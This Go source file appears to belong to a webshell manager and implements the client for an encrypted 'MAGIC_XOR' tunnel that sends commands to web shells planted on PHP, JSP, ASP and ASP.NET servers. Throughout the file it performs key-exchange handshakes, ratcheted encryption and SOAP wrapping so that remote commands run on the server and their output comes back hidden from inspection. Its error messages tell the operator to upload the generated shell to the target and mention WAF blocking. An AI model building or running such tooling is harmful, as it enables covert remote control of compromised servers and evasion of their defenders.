package magicxor

import (
	"context"
	"encoding/base64"
	"errors"
	"fmt"
	"log/slog"
	"math/big"
	"strings"
	"sync"
	"time"

	"aspartame/internal/engine/proto"
	"aspartame/internal/engine/proto/asmx"
	magic1 "aspartame/internal/engine/proto/magic"
	"aspartame/internal/httpx"
)

// ErrChainReseed 保留兼容：Classic ASP 已改为 X25519 换根自愈，不再返回此错误。
var ErrChainReseed = errors.New("MAGIC_XOR 链已失步：需要重新预置链根")

// errStaleSession 是"服务端 440/400，换根可解"的内部信号。
var errStaleSession = errors.New("magicxor: stale session")

// errResponseLost 是"响应在网络/解析层丢失"的内部信号（同 K 重试一次）。
var errResponseLost = errors.New("magicxor: response lost")

// errPiggyUnsupported 表示目标壳是旧版，不识别"握手 + 命令"拼接帧 → 回退单独握手。
var errPiggyUnsupported = errors.New("magicxor: piggyback re-root unsupported")

type staleSessionError struct{ reason string }

func (e *staleSessionError) Error() string { return e.reason }
func (e *staleSessionError) Unwrap() error { return errStaleSession }

// Request 是一次 magicxor 隧道命令的目标上下文。
type Request struct {
	URL string
	// CardName 仅用于日志。
	CardName string
	// Language 卡片类型（PHP/JSP/ASPX/ASHX/ASMX/ASP）。
	Language string
	// HMACKeyBase64 服务端 shell 内嵌的 32 字节认证密钥（base64）。
	HMACKeyBase64 string
	// MagicPrimeHex 生成 shell 时随机写入壳里的 DH 素数（hex；JSP 1024 位、其余 2048 位）。
	// PHP/JSP 分支必填；ASP（X25519）与 C# 三兄弟（CNG P-256）忽略（曲线固定，无公开参数要带）。
	MagicPrimeHex string
	// MagicRootHex/MagicRootPath 仅为兼容 MAGIC v3 与旧卡保留；
	// MAGIC_XOR 的 ASP 分支已改 X25519 换根，不再读取这两个字段。
	MagicRootHex  string
	MagicRootPath string
	// Scope 保留字段（magicxor 是单链，不做多会话隔离）。
	Scope string

	Proxy   *httpx.ProxyConfig
	Headers map[string]string
	Timeout time.Duration
}

// Client 是 MAGIC_XOR 客户端。每种 (URL, KEY, prime, lang) 在进程内维护一条链；
// entry.mu 覆盖整条命令往返，棘轮不允许并发推进。
type Client struct {
	http *httpx.Client
	log  *slog.Logger

	mu      sync.Mutex
	entries map[string]*sessionEntry

	frameMu sync.Mutex
	frames  map[string]*proto.FrameTrim

	staleRetries int
	newScalar    func() (*big.Int, error)
	lockWait     time.Duration
}

type sessionEntry struct {
	mu      sync.Mutex
	sess    *Session
	fp      string
	urlKey  string
	lang    string
	piggyOK bool
}

// New 创建客户端。httpClient 为 nil 时新建。
func New(httpClient *httpx.Client) *Client {
	if httpClient == nil {
		httpClient = httpx.New()
	}
	return &Client{
		http:         httpClient,
		log:          slog.Default().With("proto", "magicxor"),
		entries:      map[string]*sessionEntry{},
		frames:       map[string]*proto.FrameTrim{},
		staleRetries: 3,
		newScalar:    RandomScalar,
		lockWait:     magic1.DefaultCommandLockWait,
	}
}

// SendCommand 执行一次加密往返（自动握手/换根/失步重试）。
func (c *Client) SendCommand(ctx context.Context, req Request, plain []byte) (string, error) {
	if strings.TrimSpace(req.URL) == "" {
		return "", errors.New("MAGIC_XOR shell: missing URL")
	}
	lang := upper(req.Language)
	if lang == "ASP" {
		return c.sendASP(ctx, req, plain)
	}
	if lang == "ASPX" || lang == "ASHX" || lang == "ASMX" {
		// C# 三兄弟已改 CNG P-256 握手（不再需要 magicPrimeHex / System.Numerics）。
		return c.sendCngP256(ctx, req, plain)
	}
	return c.sendDH(ctx, req, lang, plain)
}

// Invalidate 主动淘汰某目标的内存会话（换密钥/删卡片后调用）。
func (c *Client) Invalidate(_ context.Context, req Request) {
	urlKey := entryURL(req.URL)
	lang := upper(req.Language)
	c.mu.Lock()
	var targets []*sessionEntry
	for _, e := range c.entries {
		if e.urlKey == urlKey && e.lang == lang {
			targets = append(targets, e)
		}
	}
	c.mu.Unlock()
	for _, e := range targets {
		e.mu.Lock()
		e.reset()
		e.mu.Unlock()
	}
}

// ---- 一次性 DH 换根 + 棘轮（PHP/JSP/ASPX/ASHX/ASMX） ----

func (c *Client) sendDH(ctx context.Context, req Request, lang string, plain []byte) (string, error) {
	key, fp, err := loadKey(req)
	if err != nil {
		return "", err
	}
	prime, err := ParsePrimeHex(req.MagicPrimeHex)
	if err != nil {
		return "", err
	}

	e := c.entry(req, fp, lang, Hex(SHA256(prime.Bytes())))
	if !proto.LockContext(ctx, &e.mu, c.lockWait) {
		return "", fmt.Errorf("MAGIC_XOR 目标正在执行上一条命令（等待 %s 超时），请稍后重试", c.lockWait)
	}
	defer e.mu.Unlock()
	if e.fp != fp {
		e.reset()
	}
	e.fp, e.urlKey, e.lang = fp, entryURL(req.URL), lang

	var last error
	for attempt := 1; attempt <= c.staleRetries; attempt++ {
		if e.sess == nil || e.sess.KCur() == nil || e.sess.ShouldRotate(time.Now()) {
			if e.sess != nil && e.sess.KCur() != nil && e.piggyOK {
				// 拼接换根：握手帧拼在触发命令前，一个 POST 完成（与 MAGIC v3 同策略）。
				out, perr := c.commandPiggy(ctx, req, key, prime, e, plain)
				if perr == nil {
					return out, nil
				}
				if errors.Is(perr, errPiggyUnsupported) {
					c.log.Info("MAGIC_XOR 壳不支持拼接换根，退回单独握手", "url", req.URL, "lang", lang)
					e.piggyOK = false
				} else if errors.Is(perr, errStaleSession) {
					e.wipe()
					last = perr
					continue
				} else if errors.Is(perr, errResponseLost) {
					// 命令可能已执行：不自动重放（与 commandOnce 响应丢失同语义）。
					e.wipe()
					return "", fmt.Errorf("MAGIC_XOR 拼接换根响应丢失：命令可能已执行，会话已重置；请确认结果后再重试")
				} else {
					return "", perr
				}
			}
			sess, err := c.handshake(ctx, req, key, prime)
			if err != nil {
				// 握手是幂等的（总是从 KEY 起链），响应丢失可直接重试。
				if errors.Is(err, errResponseLost) && attempt < c.staleRetries {
					last = err
					continue
				}
				return "", err
			}
			if e.sess != nil {
				e.sess.Wipe()
			}
			e.sess = sess
			c.log.Debug("MAGIC_XOR 换根完成", "url", req.URL, "attempt", attempt)
		}

		out, err := c.commandOnce(ctx, req, e.sess, plain)
		if err == nil {
			return out, nil
		}
		last = err
		if errors.Is(err, errStaleSession) {
			c.log.Info("MAGIC_XOR 链失步，换根后重试", "url", req.URL,
				"attempt", attempt, "max", c.staleRetries, "reason", err.Error())
			e.wipe()
			continue
		}
		if errors.Is(err, errResponseLost) {
			// 服务端可能没收到请求（同 K 重试）；若已处理则 tag 对不上，说明命令
			// 大概率已执行。不自动重放，避免 calc 这类命令被执行两次。
			out, err2 := c.commandOnce(ctx, req, e.sess, plain)
			if err2 == nil {
				return out, nil
			}
			last = err2
			if errors.Is(err2, errStaleSession) {
				e.wipe()
				return "", fmt.Errorf("MAGIC_XOR 响应丢失且目标端已推进链值：命令可能已执行，会话已重置；请确认结果后再重试")
			}
			return "", err2
		}
		return "", err
	}
	if last == nil {
		last = errors.New("未知原因")
	}
	return "", fmt.Errorf("MAGIC_XOR 命令失败（已尝试 %d 次）: %w", c.staleRetries, last)
}

// handshake 发起一次换根。基准固定为 KEY：目标端握手会原地重置状态，
// 因此任何时刻重试都能重新对齐（不需要旧链，也不存在基准分叉）。
func (c *Client) handshake(ctx context.Context, req Request, key []byte, prime *big.Int) (*Session, error) {
	x, err := c.newScalar()
	if err != nil {
		return nil, err
	}
	frame, cBytes, r, err := SealHandshakeRequest(key, prime, x)
	if err != nil {
		return nil, err
	}
	start := time.Now()
	resp := c.post(ctx, req, B64(frame))
	cost := time.Since(start)
	if resp.Failed() {
		return nil, fmt.Errorf("MAGIC_XOR 换根失败: %s", resp.Error)
	}
	if !resp.OK() {
		return nil, fmt.Errorf("MAGIC_XOR 换根失败: %s", explainServerError(resp))
	}
	raw, err := c.responseFrame(req, string(resp.Raw), "MAGIC_XOR 换根响应")
	if err != nil {
		return nil, fmt.Errorf("%w: %v", errResponseLost, err)
	}
	r2, s, err := OpenHandshakeResponse(raw, key, prime)
	if err != nil {
		return nil, fmt.Errorf("MAGIC_XOR 换根响应校验失败: %w", err)
	}
	z, err := SharedSecret(prime, s, x)
	if err != nil {
		return nil, err
	}
	root, err := DeriveRoot(z, key, cBytes, s, r, r2)
	if err != nil {
		return nil, err
	}
	kNew, err := MixRoot(key, root)
	if err != nil {
		return nil, err
	}
	c.log.Debug("MAGIC_XOR 换根成功", "url", req.URL, "cost", cost.Round(time.Millisecond))
	return NewSession(kNew), nil
}

func (c *Client) commandOnce(ctx context.Context, req Request, sess *Session, plain []byte) (string, error) {
	k := sess.KCur()
	if len(k) != KeyLen {
		return "", &staleSessionError{reason: "MAGIC_XOR 会话链值丢失"}
	}
	kEnc, kMac := DeriveEncKey(k), DeriveMacKey(k)
	frame, err := SealCommand(kEnc, kMac, LabelCommand, plain)
	if err != nil {
		return "", err
	}
	resp := c.post(ctx, req, B64(frame))
	if resp.Failed() {
		return "", fmt.Errorf("%w: %s", errResponseLost, resp.Error)
	}
	switch resp.Status {
	case 440, 400:
		return "", &staleSessionError{reason: explainServerError(resp)}
	case 500:
		if strings.Contains(strings.ToUpper(resp.Body), "CHAIN") {
			return "", &staleSessionError{reason: explainServerError(resp)}
		}
	}
	if !resp.OK() {
		return "", fmt.Errorf("MAGIC_XOR 命令失败: %s", explainServerError(resp))
	}
	raw, err := c.responseFrame(req, string(resp.Raw), "MAGIC_XOR 命令响应")
	if err != nil {
		return "", fmt.Errorf("%w: %v", errResponseLost, err)
	}
	out, err := OpenCommand(raw, kEnc, kMac, LabelResponse)
	if err != nil {
		return "", fmt.Errorf("%w: %v", errResponseLost, err)
	}
	sess.Advance(time.Now())
	sess.NoteBytes(int64(len(plain)))
	return string(out), nil
}

// commandPiggy 把一次 DH 换根握手拼在触发命令前，一个 POST 完成：
// 请求 = 握手帧(276B) || 命令帧；服务端用旧 K 处理命令、把状态原地换成新根
// （基为旧 K），响应 = 握手响应(276B) || 命令响应（旧 K）。
// 旧壳不识别拼接帧回 400 → errPiggyUnsupported，调用方退回单独握手（基恒为 KEY，自愈对齐）。
func (c *Client) commandPiggy(ctx context.Context, req Request, key []byte, prime *big.Int, e *sessionEntry, plain []byte) (string, error) {
	k := e.sess.KCur()
	if len(k) != KeyLen {
		return "", &staleSessionError{reason: "MAGIC_XOR 会话链值丢失"}
	}
	x, err := c.newScalar()
	if err != nil {
		return "", err
	}
	hsFrame, cBytes, r, err := SealHandshakeRequest(key, prime, x)
	if err != nil {
		return "", err
	}
	kEnc, kMac := DeriveEncKey(k), DeriveMacKey(k)
	cmdFrame, err := SealCommand(kEnc, kMac, LabelCommand, plain)
	if err != nil {
		return "", err
	}
	body := make([]byte, 0, len(hsFrame)+len(cmdFrame))
	body = append(body, hsFrame...)
	body = append(body, cmdFrame...)

	resp := c.post(ctx, req, B64(body))
	if resp.Failed() {
		return "", fmt.Errorf("%w: %s", errResponseLost, resp.Error)
	}
	switch resp.Status {
	case 400:
		return "", errPiggyUnsupported
	case 440:
		return "", &staleSessionError{reason: explainServerError(resp)}
	case 500:
		if strings.Contains(strings.ToUpper(resp.Body), "CHAIN") {
			return "", &staleSessionError{reason: explainServerError(resp)}
		}
	}
	if !resp.OK() {
		return "", fmt.Errorf("MAGIC_XOR 拼接换根命令失败: %s", explainServerError(resp))
	}
	raw, err := c.responseFrame(req, string(resp.Raw), "MAGIC_XOR 拼接换根响应")
	if err != nil {
		return "", fmt.Errorf("%w: %v", errResponseLost, err)
	}
	if len(raw) < HandshakeLen {
		return "", fmt.Errorf("%w: 换根响应只有 %d 字节", errResponseLost, len(raw))
	}
	r2, s, err := OpenHandshakeResponse(raw[:HandshakeLen], key, prime)
	if err != nil {
		return "", fmt.Errorf("%w: 换根响应校验失败: %v", errResponseLost, err)
	}
	z, err := SharedSecret(prime, s, x)
	if err != nil {
		return "", err
	}
	root, err := DeriveRoot(z, key, cBytes, s, r, r2)
	if err != nil {
		return "", err
	}
	kNew, err := MixRoot(k, root)
	if err != nil {
		return "", err
	}
	out, err := OpenCommand(raw[HandshakeLen:], kEnc, kMac, LabelResponse)
	if err != nil {
		return "", fmt.Errorf("%w: 命令响应校验失败: %v", errResponseLost, err)
	}
	old := e.sess
	e.sess = NewSession(kNew)
	old.Wipe()
	c.log.Debug("MAGIC_XOR 原地拼接换根", "url", req.URL, "lang", upper(req.Language))
	return string(out), nil
}

// ---- Classic ASP（X25519 一次性 DH 换根，单独握手） ----
//
// 与非 ASP 分支同协议（命令帧/棘轮/ROOT/MixRoot 公式不变），差别只有三处：
//  1. 握手公钥是 X25519 的 32 字节 u 坐标（握手帧 52 字节），sqrt 由
//     crypto/ecdh 计算，壳里是 graft 自 ECDH 内核的同一段梯子实现；
//  2. 不支持拼接换根：换根一律走单独握手（基准恒为 KEY，响应丢失/失步自愈）；
//  3. 不再需要 magicRootHex/副文件：长期密钥只用卡片的 hmacKeyBase64（KEY），
//     服务端当前链值只存 Application 内存，应用池回收后靠重握手恢复。

func (c *Client) sendASP(ctx context.Context, req Request, plain []byte) (string, error) {
	key, fp, err := loadKey(req)
	if err != nil {
		return "", err
	}
	e := c.entry(req, fp, "ASP", "")
	if !proto.LockContext(ctx, &e.mu, c.lockWait) {
		return "", fmt.Errorf("MAGIC_XOR ASP 目标正在执行上一条命令（等待 %s 超时），请稍后重试", c.lockWait)
	}
	defer e.mu.Unlock()
	if e.fp != fp {
		e.reset()
	}
	e.fp, e.urlKey, e.lang = fp, entryURL(req.URL), "ASP"

	var last error
	for attempt := 1; attempt <= c.staleRetries; attempt++ {
		if e.sess == nil || e.sess.KCur() == nil || e.sess.ShouldRotate(time.Now()) {
			sess, err := c.handshakeASP(ctx, req, key)
			if err != nil {
				// 握手是幂等的（总是从 KEY 起链），响应丢失可直接重试。
				if errors.Is(err, errResponseLost) && attempt < c.staleRetries {
					last = err
					continue
				}
				return "", err
			}
			if e.sess != nil {
				e.sess.Wipe()
			}
			e.sess = sess
			c.log.Debug("MAGIC_XOR ASP 换根完成", "url", req.URL, "attempt", attempt)
		}

		out, err := c.commandOnce(ctx, req, e.sess, plain)
		if err == nil {
			return out, nil
		}
		last = err
		if errors.Is(err, errStaleSession) {
			c.log.Info("MAGIC_XOR ASP 链失步，重新握手重试", "url", req.URL,
				"attempt", attempt, "max", c.staleRetries, "reason", err.Error())
			e.wipe()
			continue
		}
		if errors.Is(err, errResponseLost) {
			// 服务端可能没收到请求（同 K 重试）；若已处理则 tag 对不上，说明命令
			// 大概率已执行。不自动重放，避免 calc 这类命令被执行两次。
			out, err2 := c.commandOnce(ctx, req, e.sess, plain)
			if err2 == nil {
				return out, nil
			}
			last = err2
			if errors.Is(err2, errStaleSession) {
				e.wipe()
				return "", fmt.Errorf("MAGIC_XOR ASP 响应丢失且目标端已推进链值：命令可能已执行，会话已重置；请确认结果后再重试")
			}
			return "", err2
		}
		return "", err
	}
	if last == nil {
		last = errors.New("未知原因")
	}
	return "", fmt.Errorf("MAGIC_XOR ASP 命令失败（已尝试 %d 次）: %w", c.staleRetries, last)
}

// handshakeASP 发起一次 X25519 换根。基准固定为 KEY：目标端握手会原地重置
// Application 里的状态，因此任何时刻重试都能重新对齐，不需要旧链。
func (c *Client) handshakeASP(ctx context.Context, req Request, key []byte) (*Session, error) {
	priv, err := RandomBytes(PubLenX25519)
	if err != nil {
		return nil, err
	}
	pub, err := X25519Public(priv)
	if err != nil {
		return nil, err
	}
	r, err := RandomBytes(NonceLen)
	if err != nil {
		return nil, err
	}
	frame := concat(r, pub, HandshakeTag(key, LabelHandshake0, r, pub))
	start := time.Now()
	resp := c.post(ctx, req, B64(frame))
	cost := time.Since(start)
	if resp.Failed() {
		return nil, fmt.Errorf("MAGIC_XOR ASP 换根失败: %s", resp.Error)
	}
	if !resp.OK() {
		return nil, fmt.Errorf("MAGIC_XOR ASP 换根失败: %s", explainServerError(resp))
	}
	raw, err := c.responseFrame(req, string(resp.Raw), "MAGIC_XOR ASP 换根响应")
	if err != nil {
		return nil, fmt.Errorf("%w: %v", errResponseLost, err)
	}
	if len(raw) != HandshakeLenX25519 {
		return nil, fmt.Errorf("MAGIC_XOR ASP 换根响应长度错误: %d 字节（目标可能仍是旧纯棘轮壳，请重新生成并部署新 ASP 壳）", len(raw))
	}
	r2 := raw[:NonceLen]
	s := raw[NonceLen : NonceLen+PubLenX25519]
	tag := raw[NonceLen+PubLenX25519:]
	if !ConstantTimeEq(tag, HandshakeTag(key, LabelHandshake1, r2, s)) {
		return nil, fmt.Errorf("MAGIC_XOR ASP 换根响应校验失败: %w", ErrTagMismatch)
	}
	z, err := X25519Shared(priv, s)
	for i := range priv {
		priv[i] = 0
	}
	if err != nil {
		return nil, fmt.Errorf("MAGIC_XOR ASP 换根失败: %w", err)
	}
	root, err := DeriveRootX25519(z, key, pub, s, r, r2)
	if err != nil {
		return nil, err
	}
	kNew, err := MixRoot(key, root)
	if err != nil {
		return nil, err
	}
	c.log.Debug("MAGIC_XOR ASP 换根成功", "url", req.URL, "cost", cost.Round(time.Millisecond))
	sess := NewSession(kNew)
	// ASP 变体放宽轮换：64 条或 4MiB 明文换根（服务端硬顶 80 条），握手成本重、摊薄优先。
	sess.rotateUses = ASPMaxUsesClient
	sess.rotateBytes = ASPMaxBytesClient
	return sess, nil
}

// ---- ASPX/ASHX/ASMX（CNG P-256 换根，单独握手） ----
//
// 与有限域 DH 分支同协议（命令帧/棘轮/ROOT/MixRoot 公式不变），差别只有三处：
//  1. 握手公钥是 P-256 SEC1（65 字节，握手帧 85 字节），Z 为 32 字节 X 坐标，
//     壳端走 ECDiffieHellmanCng，不再依赖 System.Numerics 的 BigInteger；
//  2. 不支持拼接换根：单独握手且基准恒为 KEY（响应丢失/失步自愈）；
//  3. 不需要 magicPrimeHex（曲线固定，卡片只带 hmacKeyBase64）。

func (c *Client) sendCngP256(ctx context.Context, req Request, plain []byte) (string, error) {
	key, fp, err := loadKey(req)
	if err != nil {
		return "", err
	}
	lang := upper(req.Language)
	e := c.entry(req, fp, lang, "")
	if !proto.LockContext(ctx, &e.mu, c.lockWait) {
		return "", fmt.Errorf("MAGIC_XOR %s 目标正在执行上一条命令（等待 %s 超时），请稍后重试", lang, c.lockWait)
	}
	defer e.mu.Unlock()
	if e.fp != fp {
		e.reset()
	}
	e.fp, e.urlKey, e.lang = fp, entryURL(req.URL), lang

	var last error
	for attempt := 1; attempt <= c.staleRetries; attempt++ {
		if e.sess == nil || e.sess.KCur() == nil || e.sess.ShouldRotate(time.Now()) {
			sess, err := c.handshakeCngP256(ctx, req, key)
			if err != nil {
				// 握手是幂等的（总是从 KEY 起链），响应丢失可直接重试。
				if errors.Is(err, errResponseLost) && attempt < c.staleRetries {
					last = err
					continue
				}
				return "", err
			}
			if e.sess != nil {
				e.sess.Wipe()
			}
			e.sess = sess
			c.log.Debug("MAGIC_XOR 换根完成", "url", req.URL, "lang", lang, "attempt", attempt)
		}

		out, err := c.commandOnce(ctx, req, e.sess, plain)
		if err == nil {
			return out, nil
		}
		last = err
		if errors.Is(err, errStaleSession) {
			c.log.Info("MAGIC_XOR 链失步，重新握手重试", "url", req.URL, "lang", lang,
				"attempt", attempt, "max", c.staleRetries, "reason", err.Error())
			e.wipe()
			continue
		}
		if errors.Is(err, errResponseLost) {
			// 服务端可能没收到请求（同 K 重试）；若已处理则 tag 对不上，说明命令
			// 大概率已执行。不自动重放，避免 calc 这类命令被执行两次。
			out, err2 := c.commandOnce(ctx, req, e.sess, plain)
			if err2 == nil {
				return out, nil
			}
			last = err2
			if errors.Is(err2, errStaleSession) {
				e.wipe()
				return "", fmt.Errorf("MAGIC_XOR %s 响应丢失且目标端已推进链值：命令可能已执行，会话已重置；请确认结果后再重试", lang)
			}
			return "", err2
		}
		return "", err
	}
	if last == nil {
		last = errors.New("未知原因")
	}
	return "", fmt.Errorf("MAGIC_XOR %s 命令失败（已尝试 %d 次）: %w", lang, c.staleRetries, last)
}

// handshakeCngP256 发起一次 P-256 换根。基准固定为 KEY：目标端握手会原地重置
// 静态状态，因此任何时刻重试都能重新对齐，不需要旧链。
func (c *Client) handshakeCngP256(ctx context.Context, req Request, key []byte) (*Session, error) {
	priv, err := RandomBytes(SharedLenP256)
	if err != nil {
		return nil, err
	}
	pub, err := P256Public(priv)
	if err != nil {
		return nil, err
	}
	r, err := RandomBytes(NonceLen)
	if err != nil {
		return nil, err
	}
	lang := upper(req.Language)
	frame := concat(r, pub, HandshakeTag(key, LabelHandshake0, r, pub))
	start := time.Now()
	resp := c.post(ctx, req, B64(frame))
	cost := time.Since(start)
	if resp.Failed() {
		return nil, fmt.Errorf("MAGIC_XOR %s 换根失败: %s", lang, resp.Error)
	}
	if !resp.OK() {
		return nil, fmt.Errorf("MAGIC_XOR %s 换根失败: %s", lang, explainServerError(resp))
	}
	raw, err := c.responseFrame(req, string(resp.Raw), "MAGIC_XOR 换根响应")
	if err != nil {
		return nil, fmt.Errorf("%w: %v", errResponseLost, err)
	}
	if len(raw) != HandshakeLenP256 {
		return nil, fmt.Errorf("MAGIC_XOR %s 换根响应长度错误: %d 字节（目标可能仍是旧有限域 DH 壳，请重新生成并部署新 %s 壳）", lang, len(raw), lang)
	}
	r2 := raw[:NonceLen]
	s := raw[NonceLen : NonceLen+PubLenP256]
	tag := raw[NonceLen+PubLenP256:]
	if !ConstantTimeEq(tag, HandshakeTag(key, LabelHandshake1, r2, s)) {
		return nil, fmt.Errorf("MAGIC_XOR %s 换根响应校验失败: %w", lang, ErrTagMismatch)
	}
	z, err := P256Shared(priv, s)
	for i := range priv {
		priv[i] = 0
	}
	if err != nil {
		return nil, fmt.Errorf("MAGIC_XOR %s 换根失败: %w", lang, err)
	}
	// .NET Framework ECDiffieHellmanCng.DeriveKeyMaterial 默认先对原始 X 坐标做
	// SHA-256 KDF（与 ECDH 客户端对 ASPX 的补偿一致，见 proto/ecdh/client.go serverZ）。
	z = SHA256(z)
	root, err := DeriveRootP256(z, key, pub, s, r, r2)
	if err != nil {
		return nil, err
	}
	kNew, err := MixRoot(key, root)
	if err != nil {
		return nil, err
	}
	c.log.Debug("MAGIC_XOR 换根成功", "url", req.URL, "lang", lang, "cost", cost.Round(time.Millisecond))
	return NewSession(kNew), nil
}

// ---- 会话表 ----

func entryURL(raw string) string { return strings.TrimSpace(raw) }

func (c *Client) entry(req Request, fp, lang, extra string) *sessionEntry {
	key := entryURL(req.URL) + "\x00" + fp + "\x00" + lang
	if extra != "" {
		key += "\x00" + extra
	}
	c.mu.Lock()
	defer c.mu.Unlock()
	e := c.entries[key]
	if e == nil {
		e = &sessionEntry{fp: fp, urlKey: entryURL(req.URL), lang: lang, piggyOK: true}
		c.entries[key] = e
	}
	return e
}

func (e *sessionEntry) wipe() {
	if e.sess != nil {
		e.sess.Wipe()
	}
	e.sess = nil
}

func (e *sessionEntry) reset() {
	e.wipe()
	e.fp = ""
}

// ---- HTTP ----

func (c *Client) isASMX(req Request) bool {
	return strings.EqualFold(strings.TrimSpace(req.Language), "ASMX")
}

func (c *Client) post(ctx context.Context, req Request, body string) *httpx.Response {
	timeout := req.Timeout
	if timeout <= 0 {
		timeout = httpx.DefaultTimeout
	}
	opts := httpx.Options{
		Proxy:           req.Proxy,
		RequestCharset:  "UTF-8",
		ResponseCharset: "UTF-8",
		ReadTimeout:     timeout,
	}
	if c.isASMX(req) {
		headers := map[string]string{}
		for k, v := range req.Headers {
			switch strings.ToLower(k) {
			case "content-type", "soapaction":
				continue
			}
			headers[k] = v
		}
		opts.Headers = headers
		opts.ProtocolHeaders = map[string]string{
			"Content-Type": proto.SOAPContentType,
			"SOAPAction":   proto.SOAPAction,
		}
		return c.http.PostRaw(ctx, req.URL, asmx.Wrap(body), opts)
	}
	opts.Headers = req.Headers
	return c.http.PostRaw(ctx, req.URL, body, opts)
}

// responseFrame 把响应体解成协议帧：ASMX 先解 SOAP 信封，再 base64 解码。
func (c *Client) responseFrame(req Request, body, what string) ([]byte, error) {
	raw := strings.TrimSpace(body)
	if raw == "" {
		return nil, fmt.Errorf("%s body 为空", what)
	}
	if c.isASMX(req) {
		raw = strings.TrimSpace(asmx.Unwrap(raw))
		if raw == "" {
			return nil, fmt.Errorf("%s：SOAP 响应里没有 <RunResult> 帧（服务端异常？）", what)
		}
	}
	if strings.HasPrefix(raw, "<") {
		return nil, fmt.Errorf("%s：URL 返回的是 HTML 页面而不是 MAGIC_XOR 帧（shell 文件不存在/路径错/被 WAF 拦截），body=%s",
			what, Preview(raw, 200))
	}
	trimmed, ok := c.trimFrame(req, raw)
	if !ok {
		return nil, fmt.Errorf("%s：响应里找不到 base64 帧（body=%s）", what, Preview(raw, 200))
	}
	frame, err := Unb64(trimmed)
	if err == nil {
		return frame, nil
	}
	c.dropFrame(req)
	if trimmed2, ok2 := c.trimFrame(req, raw); ok2 {
		if frame2, err2 := Unb64(trimmed2); err2 == nil {
			return frame2, nil
		}
	}
	return nil, fmt.Errorf("%s base64 解码失败: %w（body=%s）", what, err, Preview(raw, 200))
}

func (c *Client) trimFrame(req Request, raw string) (string, bool) {
	key := req.URL + "\x00" + upper(req.Language)
	c.frameMu.Lock()
	ft := c.frames[key]
	c.frameMu.Unlock()
	if ft != nil {
		if out, ok := ft.Apply(raw); ok {
			return out, true
		}
	}
	ft, frame, ok := proto.NewFrameTrim(raw)
	if !ok {
		return "", false
	}
	c.frameMu.Lock()
	c.frames[key] = ft
	c.frameMu.Unlock()
	return frame, true
}

func (c *Client) dropFrame(req Request) {
	key := req.URL + "\x00" + upper(req.Language)
	c.frameMu.Lock()
	delete(c.frames, key)
	c.frameMu.Unlock()
}

// ---- 密钥 ----

func loadKey(req Request) ([]byte, string, error) {
	b64 := strings.TrimSpace(req.HMACKeyBase64)
	if b64 == "" {
		return nil, "", errors.New("MAGIC_XOR 未配置密钥: 加密器=MAGIC_XOR 但卡片没有 hmacKeyBase64")
	}
	key, err := base64.StdEncoding.DecodeString(b64)
	if err != nil {
		return nil, "", fmt.Errorf("MAGIC_XOR key 不是合法 base64: %w", err)
	}
	if len(key) != KeyLen {
		return nil, "", fmt.Errorf("MAGIC_XOR 密钥必须是 %d 字节 base64; 实际 %d 字节", KeyLen, len(key))
	}
	return key, Hex(SHA256(key)), nil
}

// explainServerError 把服务端状态码翻成可操作提示。
func explainServerError(resp *httpx.Response) string {
	body := strings.TrimSpace(resp.Body)
	contentType := strings.ToLower(resp.Headers.Get("Content-Type"))
	isHTML := strings.Contains(contentType, "text/html") ||
		strings.HasPrefix(strings.ToLower(body), "<!doctype") ||
		strings.HasPrefix(strings.ToLower(body), "<html")
	switch {
	case resp.Status == 440:
		return "链已失步/过期(440)：服务端状态与客户端不一致。客户端会自动换根重试；仍失败请检查 KEY/素数与 shell 是否一致。"
	case resp.Status == 400:
		return "服务端拒绝帧(400)：客户端 KEY/素数与服务端 shell 内嵌值不一致，或帧损坏。"
	case resp.Status == 404 && isHTML:
		return "HTTP 404：这个 URL 上没有找到 shell 文件 —— 服务器返回的是网页 404 页面（不是 MAGIC_XOR 协议帧）。请检查卡片 URL/文件名，或先把生成的 shell 上传到该路径。"
	case resp.Status == 404:
		return "MAGIC_XOR 404：shell 已执行，但不认识这个帧 —— 客户端/服务端模板版本不一致；请重新生成并部署 MAGIC_XOR shell。"
	case resp.Status == 502 || resp.Status == 503 || resp.Status == 504:
		return fmt.Sprintf("HTTP %d：反向代理后面的应用服务没起来（或上游地址不对），shell 还没被执行。", resp.Status)
	case resp.Status == 500 && strings.Contains(strings.ToUpper(body), "CHAIN"):
		return "链已失步(500/CHAIN)：服务端会话状态与客户端不一致，客户端会自动重新握手；仍失败请检查 KEY 与 shell 是否一致，或重新部署。"
	case resp.Status == 500:
		return "服务端 500：shell 内嵌的 KEY/素数不完整、目标缺少 bcmath（或 .NET/Java 加密能力），或执行异常。"
	case resp.Status == 0:
		return resp.Error
	case body == "":
		return fmt.Sprintf("HTTP %d（空响应体）", resp.Status)
	default:
		return fmt.Sprintf("HTTP %d，服务端返回: %s", resp.Status, Preview(body, 300))
	}
}

func upper(s string) string { return strings.ToUpper(strings.TrimSpace(s)) }
